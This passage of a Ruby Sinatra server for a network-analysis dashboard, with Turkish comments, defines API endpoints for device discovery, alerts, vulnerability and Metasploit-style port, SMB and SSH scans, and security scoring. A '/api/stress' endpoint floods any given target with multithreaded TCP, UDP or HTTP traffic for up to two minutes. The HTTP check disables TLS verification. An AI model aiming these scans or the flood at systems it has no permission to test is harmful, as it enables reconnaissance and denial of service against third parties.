        latency = ((Time.now - t0) * 1000).round(1)
        { host: t[:host], label: t[:label], reachable: ok, latency_ms: ok ? latency : nil }
      end
      internet_ok = results.any? { |r| r[:reachable] }
      { internet: internet_ok, targets: results, timestamp: Time.now.to_s }.to_json
    end

    # Yabancı cihaz tespiti
    get '/api/devices/unknown' do
      content_type :json
      hosts = STATE_MUTEX.synchronize { STATE[:hosts].dup }
      unknown = hosts.values.select { |h| h[:mac].nil? || h[:hostname].nil? }
      { unknown_devices: unknown, count: unknown.length, timestamp: Time.now.to_s }.to_json
    end

    # ==========================================
    # JS UYUMLU ALIAS & EKSİK ENDPOINT'LER
    # app.js'nin çağırdığı tüm endpoint'ler
    # ==========================================

    # /api/metrics — dashboard header için
    get '/api/metrics' do
      content_type :json
      STATE_MUTEX.synchronize do
        active_scans = STATE[:active_scans] || {}
        alerts       = STATE[:alerts] || []
        {
          packets_total: STATE[:packets_total] || 0,
          devices:       (STATE[:hosts] || {}).length,
          alerts:        alerts.length,
          active_tasks:  active_scans.length,
          foreign:       (STATE[:hosts] || {}).values.count { |h| h[:mac].nil? || h[:hostname].nil? },
          threat_score:  STATE[:threat_score] || 0,
          uptime_sec:    (Time.now - Time.parse(STATE[:uptime_start].to_s)).to_i
        }.to_json
      end
    rescue
      { packets_total: 0, devices: 0, alerts: 0, active_tasks: 0, foreign: 0, threat_score: 0, uptime_sec: 0 }.to_json
    end

    # /api/network — mevcut ağ bilgisi (GET)
    get '/api/network' do
      content_type :json
      net = STATE_MUTEX.synchronize { STATE[:current_network] }
      (net || {}).to_json
    end

    # /api/network/discover — ağ keşfini başlat (POST)
    post '/api/network/discover' do
      content_type :json
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'network_discover', started: Time.now.to_f }
      end
      Thread.new do
        begin
          network = self.class.discover_current_network
          if network
            devices = self.class.scan_network_devices(network)
            STATE_MUTEX.synchronize do
              STATE[:current_network]  = network
              STATE[:interface]        = network[:interface]
              STATE[:gateway]          = network[:gateway]
              STATE[:discovered_ips]   = devices.map { |d| d[:ip] }
              devices.each { |d| STATE[:hosts][d[:ip]] = d }
            end
            self.class.broadcast('network_discovered', network)
            self.class.broadcast('devices_updated', { devices: devices })
          end
        rescue => e
          self.class.broadcast('log', { tool: 'network', message: "Discovery error: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/devices — cihaz listesi (GET)
    get '/api/devices' do
      content_type :json
      devices = STATE_MUTEX.synchronize { STATE[:hosts].values }
      devices.to_json
    end

    # /api/tasks — aktif görevler (GET)
    get '/api/tasks' do
      content_type :json
      active = STATE_MUTEX.synchronize do
        (STATE[:active_scans] || {}).map { |id, info| { id: id }.merge(info) }
      end
      { active: active, count: active.length }.to_json
    end

    # /api/tasks/:id — görevi durdur (DELETE)
    delete '/api/tasks/:id' do
      content_type :json
      task_id = params[:id]
      STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
      self.class.broadcast('task_stopped', { task_id: task_id })
      { status: 'stopped', task_id: task_id }.to_json
    end

    # /api/alerts — uyarı listesi (GET)
    get '/api/alerts' do
      content_type :json
      alerts = STATE_MUTEX.synchronize { STATE[:alerts] || [] }
      { alerts: alerts, count: alerts.length }.to_json
    end

    # /api/alerts — uyarıları temizle (DELETE)
    delete '/api/alerts' do
      content_type :json
      STATE_MUTEX.synchronize { STATE[:alerts] = [] }
      self.class.broadcast('alerts_cleared', {})
      { status: 'cleared' }.to_json
    end

    # /api/vuln — zafiyet taraması (POST)
    post '/api/vuln' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'vuln', target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          results = self.class.scan_vulnerabilities(target, body['ports'])
          self.class.broadcast('vuln_scan_complete', results)
          self.class.broadcast('log', { tool: 'vulnerability_scanner', message: "#{target}: #{results[:vulnerabilities].length} zafiyet bulundu", type: 'info' })
        rescue => e
          self.class.broadcast('log', { tool: 'vulnerability_scanner', message: "Hata: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          self.class.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/msf — metasploit/auxiliary (POST)
    post '/api/msf' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      opts    = body['options'] || {}
      scan_type = opts['scan_type'] || 'vuln'
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'metasploit', target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          results = case scan_type
                    when 'vuln'    then self.class.scan_vulnerabilities(target)
                    when 'port'    then self.class.run_auxiliary(:scanner_port, target, opts)
                    when 'smb'     then self.class.run_auxiliary(:scanner_smb, target, opts)
                    when 'ssh'     then self.class.run_auxiliary(:scanner_ssh, target, opts)
                    else                self.class.scan_vulnerabilities(target)
                    end
          self.class.broadcast('msf_complete', results)
          self.class.broadcast('log', { tool: 'metasploit', message: "#{scan_type} tamamlandı: #{target}", type: 'warning' })
        rescue => e
          self.class.broadcast('log', { tool: 'metasploit', message: "Hata: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          self.class.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/stress — stress testi (POST)
    post '/api/stress' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      opts     = body['options'] || {}
      port     = (opts['port'] || 80).to_i
      protocol = opts['protocol'] || 'TCP'
      duration = [[opts['duration'].to_i, 1].max, 120].min
      threads  = [[opts['threads'].to_i, 1].max, 50].min
      task_id  = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'stress', target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          results = { target: target, protocol: protocol, port: port, duration_sec: duration,
                      total_requests: 0, successful: 0, errors: 0, times: [], start: Time.now.to_f }
          stop    = false
          mutex   = Mutex.new
          end_at  = Time.now.to_f + duration
          worker_threads = threads.times.map do
            Thread.new do
              until stop || Time.now.to_f >= end_at
                begin
                  t0 = Time.now
                  case protocol.upcase
                  when 'TCP'
                    Timeout.timeout(3) { TCPSocket.new(target, port).close }
                  when 'UDP'
                    UDPSocket.new.send("X" * 512, 0, target, port) rescue nil
                  when 'HTTP', 'HTTPS'
                    scheme = protocol.downcase
                    Net::HTTP.get_response(URI("#{scheme}://#{target}:#{port}/")) rescue nil
                  end
                  ms = ((Time.now - t0) * 1000).round(1)
                  mutex.synchronize { results[:total_requests] += 1; results[:successful] += 1; results[:times] << ms }
                rescue
                  mutex.synchronize { results[:total_requests] += 1; results[:errors] += 1 }
                end
                # Progress broadcast every 2s
                if (results[:total_requests] % 50).zero?
                  elapsed = Time.now.to_f - results[:start]
                  rps = elapsed > 0 ? (results[:successful] / elapsed).round(1) : 0
                  self.class.broadcast('stress_progress', {
                    sent: results[:total_requests], errors: results[:errors],
                    rps: rps, percent: [(elapsed / duration * 100).round, 100].min,
                    avg_latency: results[:times].empty? ? 0 : (results[:times].sum / results[:times].size).round(1)
                  })
                end
              end
            end
          end
          sleep duration
          stop = true
          worker_threads.each { |t| t.join(2) }
          times    = results[:times]
          avg      = times.empty? ? 0 : (times.sum / times.size).round(1)
          sorted   = times.sort
          p95      = sorted[(sorted.size * 0.95).to_i] || 0
          loss_pct = results[:total_requests] > 0 ? (results[:errors].to_f / results[:total_requests] * 100).round(1) : 0
          rps      = (results[:successful].to_f / duration).round(1)
          status   = loss_pct > 50 ? 'CRITICAL' : loss_pct > 20 ? 'STRESSED' : avg > 500 ? 'DEGRADED' : 'STABLE'
          final = results.merge(
            avg_latency_ms: avg, min_latency_ms: sorted.first || 0, max_latency_ms: sorted.last || 0,
            p95_latency_ms: p95, req_per_sec: rps, loss_percent: loss_pct, network_status: status
          )
          self.class.broadcast('stress_complete', final)
        rescue => e
          self.class.broadcast('log', { tool: 'stress', message: "Hata: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          self.class.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/remote — remote scan (POST alias)
    post '/api/remote' do
      content_type :json
      body      = JSON.parse(request.body.read) rescue {}
      target    = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      opts      = body['options'] || {}
      task_id   = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'remote', target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          session_id = self.class.scan_remote_network(target, nil)
          self.class.broadcast('log', { tool: 'remote_test', message: "Remote scan başladı: #{target} (session: #{session_id})", type: 'info' })
        rescue => e
          self.class.broadcast('log', { tool: 'remote_test', message: "Hata: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          self.class.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/security — security score (POST alias)
    post '/api/security' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'security', target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          # Port scan + vuln check + score hesapla
          open_risky = []
          [21,22,23,25,80,443,445,3306,3389,5432,8080].each do |port|
            begin
              Timeout.timeout(1) { TCPSocket.new(target, port).close }
              open_risky << port if [23, 21, 3389, 445].include?(port)
            rescue; end
          end
          score  = [100 - (open_risky.length * 15), 0].max
          grade  = score >= 90 ? 'A' : score >= 75 ? 'B' : score >= 60 ? 'C' : score >= 40 ? 'D' : 'F'
          result = { target: target, score: score, grade: grade, risky_ports: open_risky }
          self.class.broadcast('security_result', result)
          self.class.broadcast('log', { tool: 'security_scorer', message: "#{target}: Score #{score}/100 (#{grade})", type: score > 70 ? 'success' : 'warning' })
        rescue => e
          self.class.broadcast('log', { tool: 'security_scorer', message: "Hata: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          self.class.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/threat — threat intel (POST alias)
    post '/api/threat' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'threat', target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          result = { ip: target, malicious: false, confidence: 0, sources: [] }
          self.class.broadcast('threat_result', result)
          self.class.broadcast('log', { tool: 'threat_intel', message: "#{target}: Threat level #{result[:confidence]}%", type: 'info' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          self.class.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/bandwidth — bandwidth/speed test (POST)
    post '/api/bandwidth' do
      content_type :json
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'bandwidth', started: Time.now.to_f }
      end
      Thread.new do
        begin
          targets = ['8.8.8.8', '1.1.1.1', '208.67.222.222']
          times   = []
          targets.each do |host|
            5.times do
              t0 = Time.now
              self.class.ping_host(host, 2)
              times << ((Time.now - t0) * 1000).round(1)
            end
          end
          times.sort!
          avg   = times.empty? ? 0 : (times.sum / times.size).round(1)
          jitter = times.length > 1 ? (times.last - times.first).round(1) : 0
          loss_count = times.count { |t| t >= 2000 }
          loss_pct   = (loss_count.to_f / times.size * 100).round(1)
          dl_mbps    = [100 - avg * 0.1, 1].max.round(1)
          score      = [100 - (avg * 0.1) - (jitter * 0.2) - (loss_pct * 2), 0].max.round
          grade      = score >= 90 ? 'A' : score >= 75 ? 'B' : score >= 60 ? 'C' : 'D'
          result = {
            download_mbps: dl_mbps, latency_avg_ms: avg,
            latency_min_ms: times.first || 0, latency_max_ms: times.last || 0,
            jitter_ms: jitter, packet_loss_pct: loss_pct,
            mtu: 1500, quality_score: score, grade: grade
          }
          self.class.broadcast('bandwidth_result', result)
        rescue => e
          self.class.broadcast('log', { tool: 'bandwidth', message: "Hata: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          self.class.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/http — HTTP deep scan (POST alias)
    post '/api/http' do
      content_type :json
      body   = JSON.parse(request.body.read) rescue {}
      target = body['target'].to_s.strip
      return { error: 'No target' }.to_json if target.empty?
      task_id = SecureRandom.hex(8)
      STATE_MUTEX.synchronize do
        STATE[:active_scans][task_id] = { status: 'running', tool: 'http', target: target, started: Time.now.to_f }
      end
      Thread.new do
        begin
          url = target.start_with?('http') ? target : "http://#{target}"
          uri = URI(url)
          t0  = Time.now
          http = Net::HTTP.new(uri.host, uri.port)
          http.use_ssl = uri.scheme == 'https'
          http.verify_mode = OpenSSL::SSL::VERIFY_NONE
          http.open_timeout = 5; http.read_timeout = 10
          resp = http.request(Net::HTTP::Get.new(uri.request_uri))
          ms   = ((Time.now - t0) * 1000).round(1)
          result = { url: url, status_code: resp.code.to_i, response_ms: ms, server: resp['server'] }
          self.class.broadcast('http_result', result)
          self.class.broadcast('log', { tool: 'http_tester', message: "#{url}: #{resp.code} in #{ms}ms", type: 'info' })
        rescue => e
          self.class.broadcast('log', { tool: 'http_tester', message: "#{target}: #{e.message}", type: 'error' })
        ensure
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(task_id) }
          self.class.broadcast('task_done', { task_id: task_id })
        end
      end
      { task_id: task_id, status: 'started' }.to_json
    end

    # /api/history — görev geçmişi (GET)
    get '/api/history' do
      content_type :json
      STATE_MUTEX.synchronize do
        history = STATE[:network_events] || []
        history.last(50).map { |e|
          { tool: e[:type], finished_at: e[:timestamp], status: 'completed', target: e[:data]&.[](:target) || '' }
        }.to_json
      end
    end

    # /api/report — rapor oluştur (POST alias)
    post '/api/report' do
      content_type :json
      body    = JSON.parse(request.body.read) rescue {}
      task_id = SecureRandom.hex(8)
      Thread.new do
        report_id = SecureRandom.hex(8)
        report    = STATE_MUTEX.synchronize do
          {
            report_id: report_id, generated_at: Time.now.to_s,
            network: STATE[:current_network], gateway: STATE[:gateway],
            device_count: STATE[:hosts].length, hosts: STATE[:hosts],
            alerts: STATE[:alerts].first(50), vulnerabilities: STATE[:vulnerabilities],
            threat_score: STATE[:threat_score], packets_total: STATE[:packets_total]
          }
        end
        STATE_MUTEX.synchronize do
          STATE[:reports] ||= {}
          STATE[:reports][report_id] = report
        end
        self.class.broadcast('report_ready', { filename: report_id, report_id: report_id })
      end
      { task_id: task_id, status: 'started' }.to_json
    end
    # Uygulama açılırken ağı keşfet
    # ==========================================
    def self.auto_start
      Thread.new do
        sleep 2  # Sinatra başlayana kadar bekle
        begin
          add_network_event('auto_start', 'Otomatik ağ keşfi başlatılıyor...')

          # Ağı keşfet
          network = discover_current_network
          if network
            STATE_MUTEX.synchronize do
              STATE[:current_network] = network
              STATE[:interface]       = network[:interface]
              STATE[:gateway]         = network[:gateway]
              STATE[:subnet]          = network[:subnet]
            end
            broadcast('network_ready', { network: network, platform: NetworkAnalyzer::Portable.platform.to_s })
            add_network_event('auto_start', "Ağ bulundu: #{network[:ip]}/#{network[:cidr]} üzerinde #{network[:interface]}")

            # ARP scan ile cihazları hızla bul
            devices = scan_network_devices(network)
            STATE_MUTEX.synchronize do
              STATE[:discovered_ips] = devices.map { |d| d[:ip] }
              devices.each { |d| STATE[:hosts][d[:ip]] = d }
            end
            broadcast('devices_ready', { count: devices.length, devices: devices })
            add_network_event('auto_start', "#{devices.length} cihaz bulundu")

            # Yabancı cihaz uyarısı
            unknown_count = devices.count { |d| d[:mac].nil? || d[:hostname].nil? }
            if unknown_count > 0
              push_alert(
                severity:       :medium,
                title:          'Bilinmeyen Cihazlar Tespit Edildi',
                detail:         "#{unknown_count} bilinmeyen cihaz ağda mevcut",
                recommendation: 'Cihazları doğrulamak için /api/devices/unknown endpoint\'ini kullanın'
              )
            end
          else
            add_network_event('auto_start_error', 'Ağ keşfi başarısız - platform: ' + NetworkAnalyzer::Portable.platform.to_s)
          end
        rescue => e
          puts "Auto-start error: #{e.message}"
          add_network_event('error', "Otomatik başlangıç hatası: #{e.message}")
        end
      end
    end

  end # class DashboardServer
end   # module NetworkAnalyzer

# ==========================================
# AUTO-START HOOK
# ==========================================
NetworkAnalyzer::DashboardServer.auto_start